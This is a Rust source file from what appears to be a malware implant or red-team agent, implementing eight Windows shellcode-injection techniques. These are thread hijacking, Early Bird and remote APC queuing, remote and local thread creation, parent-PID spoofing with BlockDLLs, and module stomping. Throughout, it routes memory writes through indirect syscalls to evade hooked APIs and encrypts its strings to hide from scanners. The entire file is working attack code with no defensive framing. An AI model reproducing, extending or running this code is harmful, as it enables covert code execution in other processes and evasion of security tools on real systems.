// src/agent/injection/windows/mod.rs
#![cfg(target_os = "windows")]

pub mod bindings;
use bindings::*;

use std::ffi::c_void;
use std::ptr;
use std::mem;
use std::ffi::CString;
use crate::strcrypt_rt;
use strcrypt::aes_str;

// Shorthand for the typed Win32 FFI config (values mirror winnt.h). The
// mirrored constants in bindings.rs stay as compile-time declarations;
// runtime call sites read the typed config instead.
#[inline]
fn ffi() -> &'static crate::config::FfiWindowsConfig {
    &crate::config::config().ffi_windows
}

// --- IMPLEMENTATIONS ---

// ── Memory-operation backend ────────────────────────────────────────────
// Routes the four injection primitives through direct/indirect syscalls
// when the build's indirect_syscalls flag is set (builder default), and
// through the (hookable) Win32 APIs otherwise. This is what makes the
// syscall engine operational rather than diagnostic: injected memory is
// allocated, written, protected, and threaded without touching the hooked
// Win32 surface. The module-stomping LoadLibrary helper intentionally
// stays on Win32 - syscall-wrapping LoadLibraryA buys nothing there.
pub(crate) mod memops {
    use std::ffi::c_void;
    use std::ptr;

    /// Build flag: route via syscalls (true) or Win32 (false). Unknown
    /// config (unit tests) falls back to Win32 for stability.
    pub unsafe fn use_syscalls() -> bool {
        crate::agent::config::try_load()
            .map(|c| c.indirect_syscalls)
            .unwrap_or(false)
    }

    pub unsafe fn alloc(h_process: *mut c_void, len: usize, alloc_type: u32, protect: u32) -> *mut c_void {
        if use_syscalls() {
            let mut base: *mut c_void = ptr::null_mut();
            let mut size = len.max(1);
            let st = crate::agent::syscalls::win::nt_allocate_virtual_memory(
                h_process, &mut base, 0, &mut size, alloc_type, protect, true);
            if st >= 0 && !base.is_null() { base } else { ptr::null_mut() }
        } else {
            super::VirtualAllocEx(h_process, ptr::null_mut(), len, alloc_type, protect)
        }
    }

    pub unsafe fn write(h_process: *mut c_void, addr: *mut c_void, buf: *const c_void, len: usize) -> bool {
        if use_syscalls() {
            let mut written = 0usize;
            let st = crate::agent::syscalls::win::nt_write_virtual_memory(
                h_process, addr, buf, len, &mut written, true);
            st >= 0 && written == len
        } else {
            let mut written = 0;
            super::WriteProcessMemory(h_process, addr, buf, len, &mut written) != 0
        }
    }

    pub unsafe fn protect(h_process: *mut c_void, addr: *mut c_void, len: usize, new: u32, old: &mut u32) -> bool {
        if use_syscalls() {
            let mut base = addr;
            let mut size = len.max(1);
            let mut old_prot: u32 = 0;
            let st = crate::agent::syscalls::win::nt_protect_virtual_memory(
                h_process, &mut base, &mut size, new, &mut old_prot, true);
            *old = old_prot;
            st >= 0
        } else {
            super::VirtualProtectEx(h_process, addr, len, new, old) != 0
        }
    }

    /// Returns the new thread handle, or null on failure. `tid` is filled
    /// on the Win32 path; the syscall wrapper returns a handle only.
    pub unsafe fn create_remote_thread(h_process: *mut c_void, addr: *const c_void, param: *mut c_void, tid: &mut u32) -> *mut c_void {
        if use_syscalls() {
            let mut h: *mut c_void = ptr::null_mut();
            // THREAD_ALL_ACCESS
            let st = crate::agent::syscalls::win::nt_create_thread_ex(
                &mut h, 0x001F_FFFF, ptr::null_mut(), h_process, addr, param, 0, true);
            if st >= 0 && !h.is_null() { *tid = 0; h } else { ptr::null_mut() }
        } else {
            super::CreateRemoteThread(h_process, ptr::null_mut(), 0, addr as *mut c_void, param, 0, tid)
        }
    }
}


// 1. Remote Hijack (Aggressive)
pub unsafe fn inject_remote_hijack(pid: u32, shellcode: &[u8]) -> Result<String, String> {
    let h_process = OpenProcess(ffi().process_all_access, 0, pid);
    if h_process.is_null() { return Err(format!("{}: {}", aes_str!("OpenProcess Error"), GetLastError())); }

    let addr = memops::alloc(h_process, shellcode.len(), ffi().mem_commit | ffi().mem_reserve, ffi().page_readwrite);
    if addr.is_null() { CloseHandle(h_process); return Err(aes_str!("Alloc failed")); }

    if !memops::write(h_process, addr, shellcode.as_ptr() as *const c_void, shellcode.len()) {
        CloseHandle(h_process);
        return Err(aes_str!("Write failed"));
    }

    let mut old = 0;
    let _ = memops::protect(h_process, addr, shellcode.len(), ffi().page_execute_read, &mut old);

    let h_snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    let mut te: THREADENTRY32 = mem::zeroed();
    te.dw_size = mem::size_of::<THREADENTRY32>() as u32;
    let mut target_tid = 0;

    if Thread32First(h_snapshot, &mut te) != 0 {
        loop {
            if te.th32_owner_process_id == pid { target_tid = te.th32_thread_id; break; }
            if Thread32Next(h_snapshot, &mut te) == 0 { break; }
        }
    }
    CloseHandle(h_snapshot);

    if target_tid == 0 { CloseHandle(h_process); return Err(aes_str!("No threads found")); }

    let h_thread = OpenThread(THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_QUERY_INFORMATION, 0, target_tid);
    if h_thread.is_null() { CloseHandle(h_process); return Err(aes_str!("OpenThread failed")); }

    SuspendThread(h_thread);
    let mut ctx: CONTEXT = mem::zeroed();
    ctx.context_flags = CONTEXT_CONTROL;
    GetThreadContext(h_thread, &mut ctx);
    ctx.rip = addr as u64;
    SetThreadContext(h_thread, &ctx);
    ResumeThread(h_thread);

    CloseHandle(h_thread);
    CloseHandle(h_process);
    Ok(format!("{} {}", aes_str!("Hijacked Thread ID"), target_tid))
}

// 2. Early Bird (Stealthy)
pub unsafe fn inject_early_bird(binary: &str, shellcode: &[u8]) -> Result<String, String> {
    let app_name = CString::new(binary).map_err(|_| aes_str!("Invalid string"))?;
    let mut si: STARTUPINFOA = mem::zeroed(); si.cb = mem::size_of::<STARTUPINFOA>() as u32;
    let mut pi: PROCESS_INFORMATION = mem::zeroed();

    if CreateProcessA(app_name.as_ptr() as *mut _, ptr::null_mut(), ptr::null_mut(), ptr::null_mut(), 0, ffi().create_suspended, ptr::null_mut(), ptr::null_mut(), &mut si, &mut pi) == 0 {
        return Err(format!("{}: {}", aes_str!("CreateProcess failed"), GetLastError()));
    }

    let addr = memops::alloc(pi.h_process, shellcode.len(), ffi().mem_commit | ffi().mem_reserve, ffi().page_readwrite);
    if !memops::write(pi.h_process, addr, shellcode.as_ptr() as *const c_void, shellcode.len()) {
        let _ = CloseHandle(pi.h_thread);
        let _ = CloseHandle(pi.h_process);
        return Err(aes_str!("Write failed"));
    }
    let mut old = 0;
    let _ = memops::protect(pi.h_process, addr, shellcode.len(), ffi().page_execute_read, &mut old);

    QueueUserAPC(addr as *const c_void, pi.h_thread, 0);
    ResumeThread(pi.h_thread);

    let pid = pi.dw_process_id;
    CloseHandle(pi.h_thread);
    CloseHandle(pi.h_process);
    Ok(format!("{}: {}", aes_str!("Early Bird Success! Spawned PID"), pid))
}

// 3. Remote APC
pub unsafe fn inject_remote_apc(pid: u32, shellcode: &[u8]) -> Result<String, String> {
    let h_process = OpenProcess(ffi().process_all_access, 0, pid);
    if h_process.is_null() { return Err(format!("{}: {}", aes_str!("OpenProcess Error"), GetLastError())); }

    let addr = memops::alloc(h_process, shellcode.len(), ffi().mem_commit | ffi().mem_reserve, ffi().page_readwrite);
    if addr.is_null() { CloseHandle(h_process); return Err(aes_str!("Alloc failed")); }
    if !memops::write(h_process, addr, shellcode.as_ptr() as *const c_void, shellcode.len()) {
        CloseHandle(h_process);
        return Err(aes_str!("Write failed"));
    }
    let mut old = 0;
    let _ = memops::protect(h_process, addr, shellcode.len(), ffi().page_execute_read, &mut old);

    let h_snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    let mut te: THREADENTRY32 = mem::zeroed(); te.dw_size = mem::size_of::<THREADENTRY32>() as u32;
    let mut count = 0;

    if Thread32First(h_snapshot, &mut te) != 0 {
        loop {
            if te.th32_owner_process_id == pid {
                let h_thread = OpenThread(0x0010, 0, te.th32_thread_id); 
                if !h_thread.is_null() {
                    if QueueUserAPC(addr as *const c_void, h_thread, 0) != 0 { count += 1; }
                    CloseHandle(h_thread);
                }
            }
            if Thread32Next(h_snapshot, &mut te) == 0 { break; }
        }
    }
    CloseHandle(h_snapshot);
    CloseHandle(h_process);
    
    if count > 0 { Ok(format!("Queued APC to {} threads", count)) } else { Err(aes_str!("Failed to queue APC")) }
}

// 4. Classic Remote Thread (Stable)
pub unsafe fn inject_remote_create_thread(pid: u32, shellcode: &[u8]) -> Result<String, String> {
    let h_process = OpenProcess(ffi().process_all_access, 0, pid);
    if h_process.is_null() { return Err(format!("{}: {}", aes_str!("OpenProcess Error"), GetLastError())); }

    let addr = memops::alloc(h_process, shellcode.len(), ffi().mem_commit | ffi().mem_reserve, ffi().page_readwrite);
    if addr.is_null() { CloseHandle(h_process); return Err(aes_str!("Alloc failed")); }

    if !memops::write(h_process, addr, shellcode.as_ptr() as *const c_void, shellcode.len()) {
        CloseHandle(h_process);
        return Err(aes_str!("Write failed"));
    }

    let mut old = 0;
    let _ = memops::protect(h_process, addr, shellcode.len(), ffi().page_execute_read, &mut old);

    let mut tid = 0;
    let h_thread = memops::create_remote_thread(h_process, addr, ptr::null_mut(), &mut tid);

    if h_thread.is_null() {
        CloseHandle(h_process);
        return Err(format!("{}: {}", aes_str!("CreateRemoteThread Failed"), GetLastError()));
    }
    
    WaitForSingleObject(h_thread, 200);

    CloseHandle(h_thread);
    CloseHandle(h_process);

    Ok(format!("{} {}", aes_str!("Created Remote Thread ID"), tid))
}

// 5. Self Injection
pub unsafe fn inject_self(shellcode: &[u8]) -> Result<String, String> {
    let addr = VirtualAlloc(ptr::null_mut(), shellcode.len(), ffi().mem_commit | ffi().mem_reserve, ffi().page_readwrite);
    if addr.is_null() { return Err(aes_str!("Self Alloc Failed")); }

    ptr::copy_nonoverlapping(shellcode.as_ptr(), addr as *mut u8, shellcode.len());

    let mut old = 0;
    VirtualProtect(addr, shellcode.len(), ffi().page_execute_read, &mut old);

    let mut tid = 0;
    let h_thread = CreateThread(ptr::null_mut(), 0, addr, ptr::null_mut(), 0, &mut tid);
    
    if h_thread.is_null() { return Err(aes_str!("CreateThread Failed")); }
    CloseHandle(h_thread);

    Ok(aes_str!("Self injection running in new thread"))
}

// 6. Advanced Spawn (PPID Spoofing + BlockDLLs)
// NOTE: Syscall wrapper removed to ensure stability (fallback to VirtualAllocEx)
pub unsafe fn inject_spawn_advanced(binary: &str, parent_pid: u32, shellcode: &[u8]) -> Result<String, String> {
    // A. Open Parent
    let h_parent = OpenProcess(ffi().process_all_access, 0, parent_pid);
    if h_parent.is_null() { return Err(aes_str!("Failed to open Parent PID")); }

    // B. Initialize Attributes
    let mut size: SIZE_T = 0;
    InitializeProcThreadAttributeList(ptr::null_mut(), 2, 0, &mut size); 
    
    let mut attr_list_buffer = vec![0u8; size];
    let lp_attr_list = attr_list_buffer.as_mut_ptr() as *mut c_void;

    if InitializeProcThreadAttributeList(lp_attr_list, 2, 0, &mut size) == 0 {
        CloseHandle(h_parent); return Err(aes_str!("Init Attributes failed"));
    }

    // C. Set PPID
    if UpdateProcThreadAttribute(lp_attr_list, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &h_parent as *const _ as *const c_void, mem::size_of::<HANDLE>(), ptr::null_mut(), ptr::null_mut()) == 0 {
         return Err(aes_str!("Set PPID failed"));
    }

    // D. Set BlockDLLs
    let policy = PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON;
    if UpdateProcThreadAttribute(lp_attr_list, 0, PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY, &policy as *const _ as *const c_void, mem::size_of::<u64>(), ptr::null_mut(), ptr::null_mut()) == 0 {
        return Err(aes_str!("Set BlockDLLs failed"));
    }

    // E. Create Process with Extended Attributes
    let app_name = CString::new(binary).map_err(|_| aes_str!("Invalid string"))?;
    let mut si_ex: STARTUPINFOEXA = mem::zeroed();
    si_ex.startup_info.cb = mem::size_of::<STARTUPINFOEXA>() as u32;
    si_ex.lp_attribute_list = lp_attr_list;
    
    let mut pi: PROCESS_INFORMATION = mem::zeroed();

    let success = CreateProcessA(
        app_name.as_ptr() as *mut _, ptr::null_mut(), ptr::null_mut(), ptr::null_mut(), 
        0, 
        EXTENDED_STARTUPINFO_PRESENT | ffi().create_suspended, 
        ptr::null_mut(), ptr::null_mut(), 
        &mut si_ex.startup_info as *mut _ as *mut STARTUPINFOA, 
        &mut pi
    );

    DeleteProcThreadAttributeList(lp_attr_list);
    CloseHandle(h_parent);

    if success == 0 { return Err(format!("{}: {}", aes_str!("CreateProcess failed"), GetLastError())); }

    // F. Injection via the configured backend (syscall or Win32)
    let addr = memops::alloc(pi.h_process, shellcode.len(), ffi().mem_commit | ffi().mem_reserve, ffi().page_readwrite);
    if addr.is_null() {
        let _ = CloseHandle(pi.h_thread);
        let _ = CloseHandle(pi.h_process);
        return Err(format!("{}: {}", aes_str!("Alloc failed"), GetLastError()));
    }

    if !memops::write(pi.h_process, addr, shellcode.as_ptr() as *const c_void, shellcode.len()) {
        let _ = CloseHandle(pi.h_thread);
        let _ = CloseHandle(pi.h_process);
        return Err(aes_str!("Write failed"));
    }

    let mut old = 0;
    let _ = memops::protect(pi.h_process, addr, shellcode.len(), ffi().page_execute_read, &mut old);

    QueueUserAPC(addr as *const c_void, pi.h_thread, 0);
    ResumeThread(pi.h_thread);

    let new_pid = pi.dw_process_id;
    CloseHandle(pi.h_thread);
    CloseHandle(pi.h_process);

    Ok(format!("{}: {} ({}: {})", aes_str!("Advanced Spawn Success! PID"), new_pid, aes_str!("Parent"), parent_pid))
}


/// Enumerate the target's modules and find a .text section big enough for
/// `shellcode_len`. With `name_filter`, only a module whose base name
/// matches (case-insensitive) is considered; without it, the first
/// non-blacklisted suitable module wins. Returns (stomp address, module name).
unsafe fn find_text_slot(
    h_process: HANDLE,
    shellcode_len: usize,
    name_filter: Option<&str>,
) -> Result<Option<(LPVOID, String)>, String> {
    let mut h_mods: [HMODULE; 1024] = [ptr::null_mut(); 1024];
    let mut cb_needed: DWORD = 0;

    if EnumProcessModulesEx(
        h_process,
        h_mods.as_mut_ptr(),
        (std::mem::size_of::<HMODULE>() * h_mods.len()) as DWORD,
        &mut cb_needed,
        LIST_MODULES_ALL,
    ) == 0 {
        return Err(aes_str!("[-] EnumProcessModulesEx failed"));
    }

    let num_mods = cb_needed / std::mem::size_of::<HMODULE>() as u32;
    let mut chosen_mod: Option<(LPVOID, String)> = None;

    for &h_mod in h_mods.iter().take(num_mods as usize) {
        if h_mod.is_null() { continue; }

        let mut name_buf = [0i8; 260];
        if GetModuleBaseNameA(h_process, h_mod, name_buf.as_mut_ptr(), 260) == 0 {
            continue;
        }
        let name = std::ffi::CStr::from_ptr(name_buf.as_ptr()).to_string_lossy().to_string();
        let name_lower = name.to_lowercase();

        // Blacklist dangerous/system binaries we must never stomp.
        if name_lower.ends_with(aes_str!(".exe").as_str()) ||
           name_lower == aes_str!("ntdll.dll") ||
           name_lower == aes_str!("kernel32.dll") ||
           name_lower == aes_str!("kernelbase.dll") {
            continue;
        }

        // Name filter: the manual stomping path requires an exact module.
        if let Some(want) = name_filter {
            if name_lower != want.to_lowercase() { continue; }
        }

        let mut mod_info: MODULEINFO = std::mem::zeroed();
        if GetModuleInformation(h_process, h_mod, &mut mod_info, std::mem::size_of::<MODULEINFO>() as DWORD) == 0 {
            continue;
        }

        let base_mod = mod_info.lp_base_of_dll;

        // Read PE headers
        let mut headers = [0u8; 0x1000];
        let mut read = 0;
        if ReadProcessMemory(h_process, base_mod, headers.as_mut_ptr() as *mut c_void, headers.len(), &mut read) == 0 {
            continue;
        }

        // Parse e_lfanew
        let e_lfanew = u32::from_le_bytes([headers[0x3C], headers[0x3D], headers[0x3E], headers[0x3F]]) as usize;
        if e_lfanew + 264 > headers.len() { continue; }

        let nt_headers_offset = e_lfanew;
        let number_of_sections = u16::from_le_bytes([
            headers[nt_headers_offset + 6],
            headers[nt_headers_offset + 7],
        ]) as usize;

        let optional_header_size = u16::from_le_bytes([
            headers[nt_headers_offset + 20],
            headers[nt_headers_offset + 21],
        ]) as usize;

        let section_table_offset = nt_headers_offset + 24 + optional_header_size;

        for i in 0..number_of_sections {
            let offset = section_table_offset + (i * 40);
            if offset + 40 > headers.len() { break; }

            let name_raw = &headers[offset..offset + 8];
            if let Ok(sec_name) = std::str::from_utf8(name_raw) {
                if sec_name.trim_matches(char::from(0)) == aes_str!(".text").as_str() {
                    let virtual_size = u32::from_le_bytes([
                        headers[offset + 8], headers[offset + 9], headers[offset + 10], headers[offset + 11]
                    ]) as usize;

                    let virtual_address = u32::from_le_bytes([
                        headers[offset + 12], headers[offset + 13], headers[offset + 14], headers[offset + 15]
                    ]) as usize;

                    if shellcode_len <= virtual_size {
                        let target_addr = (base_mod as usize + virtual_address) as LPVOID;
                        chosen_mod = Some((target_addr, name));
                        break;
                    }
                }
            }
        }

        if chosen_mod.is_some() { break; }
        // Name filter: if the named module exists but its .text is too small,
        // do not fall through to another module.
        if name_filter.is_some() { break; }
    }

    Ok(chosen_mod)
}

/// Stomp shellcode into the given address and start a remote thread there.
unsafe fn stomp_and_thread(
    h_process: HANDLE,
    text_addr: LPVOID,
    mod_name: &str,
    shellcode: &[u8],
) -> Result<String, String> {
    let mut old_protect = 0;
    if !memops::protect(h_process, text_addr, shellcode.len(), ffi().page_execute_readwrite, &mut old_protect) {
        return Err(aes_str!("[-] VirtualProtectEx failed"));
    }

    if !memops::write(h_process, text_addr, shellcode.as_ptr() as *const c_void, shellcode.len()) {
        return Err(aes_str!("[-] WriteProcessMemory failed"));
    }

    let mut tmp = 0;
    let _ = memops::protect(h_process, text_addr, shellcode.len(), old_protect, &mut tmp);

    let mut tid = 0;
    let h_thread = memops::create_remote_thread(h_process, text_addr, ptr::null_mut(), &mut tid);
    if h_thread.is_null() {
        return Err(aes_str!("[-] CreateRemoteThread failed"));
    }

    CloseHandle(h_thread);
    Ok(format!("{} '{}' {} ({}: {})", aes_str!("[+] Stomped module"), mod_name, aes_str!("at .text"), aes_str!("thread ID"), tid))
}

// 7. Module Stomping (Manual/Specific)
pub unsafe fn inject_module_stomping(pid: u32, dll_name: &str, shellcode: &[u8]) -> Result<String, String> {
    let h_process = OpenProcess(ffi().process_all_access, 0, pid);
    if h_process.is_null() { return Err(aes_str!("OpenProcess failed")); }

    // Stomp the NAMED module's .text section. If it is not resident, load it
    // remotely once and retry - the previous implementation never stomped at
    // all (plain alloc + WPM + CRT) while reporting "Module Stomped (Manual)".
    let result = match find_text_slot(h_process, shellcode.len(), Some(dll_name)) {
        Ok(Some((text_addr, name))) => stomp_and_thread(h_process, text_addr, &name, shellcode),
        Ok(None) => Err(format!("{} {}", aes_str!("Module not found or .text too small:"), dll_name)),
        Err(e) => Err(e),
    };

    if result.is_ok() {
        CloseHandle(h_process);
        return result;
    }
    let first_err = result.err().unwrap_or_default();

    // Ensure the DLL is loaded, then retry the stomp exactly once.
    let kernel32_str = CString::new(aes_str!("kernel32.dll")).unwrap();
    let loadlib_str = CString::new(aes_str!("LoadLibraryA")).unwrap();
    let h_kernel32 = GetModuleHandleA(kernel32_str.as_ptr() as *mut _);
    let p_load_lib = GetProcAddress(h_kernel32, loadlib_str.as_ptr() as *mut _);
    if p_load_lib.is_null() {
        CloseHandle(h_process);
        return Err(first_err);
    }

    let dll_cstr = match CString::new(dll_name) {
        Ok(c) => c,
        Err(_) => { CloseHandle(h_process); return Err(aes_str!("Invalid DLL string")); }
    };
    let dll_path_len = dll_name.len() + 1;
    let p_dll_path = VirtualAllocEx(h_process, ptr::null_mut(), dll_path_len, ffi().mem_commit, ffi().page_readwrite);
    let mut written = 0;
    WriteProcessMemory(h_process, p_dll_path, dll_cstr.as_ptr() as *const c_void, dll_path_len, &mut written);
    let h_thread = CreateRemoteThread(h_process, ptr::null_mut(), 0, p_load_lib, p_dll_path, 0, ptr::null_mut());
    WaitForSingleObject(h_thread, 2000);
    CloseHandle(h_thread);

    let result = match find_text_slot(h_process, shellcode.len(), Some(dll_name)) {
        Ok(Some((text_addr, name))) => stomp_and_thread(h_process, text_addr, &name, shellcode),
        Ok(None) => Err(format!("{} {} ({})", aes_str!("Module not found or .text too small after load:"), dll_name, first_err)),
        Err(e) => Err(format!("{} ({})", e, first_err)),
    };
    CloseHandle(h_process);
    result
}

// 8. Module Stomping (Auto-Discovery)
pub unsafe fn inject_module_stomping_auto(pid: u32, shellcode: &[u8]) -> Result<String, String> {
    let h_process = OpenProcess(ffi().process_all_access, 0, pid);
    if h_process.is_null() { return Err(aes_str!("[-] OpenProcess failed")); }

    let chosen = match find_text_slot(h_process, shellcode.len(), None) {
        Ok(c) => c,
        Err(e) => { CloseHandle(h_process); return Err(e); }
    };

    if let Some((text_addr, mod_name)) = chosen {
        let r = stomp_and_thread(h_process, text_addr, &mod_name, shellcode);
        CloseHandle(h_process);
        r
    } else {
        CloseHandle(h_process);
        Err(aes_str!("[-] No suitable module found to stomp"))
    }
}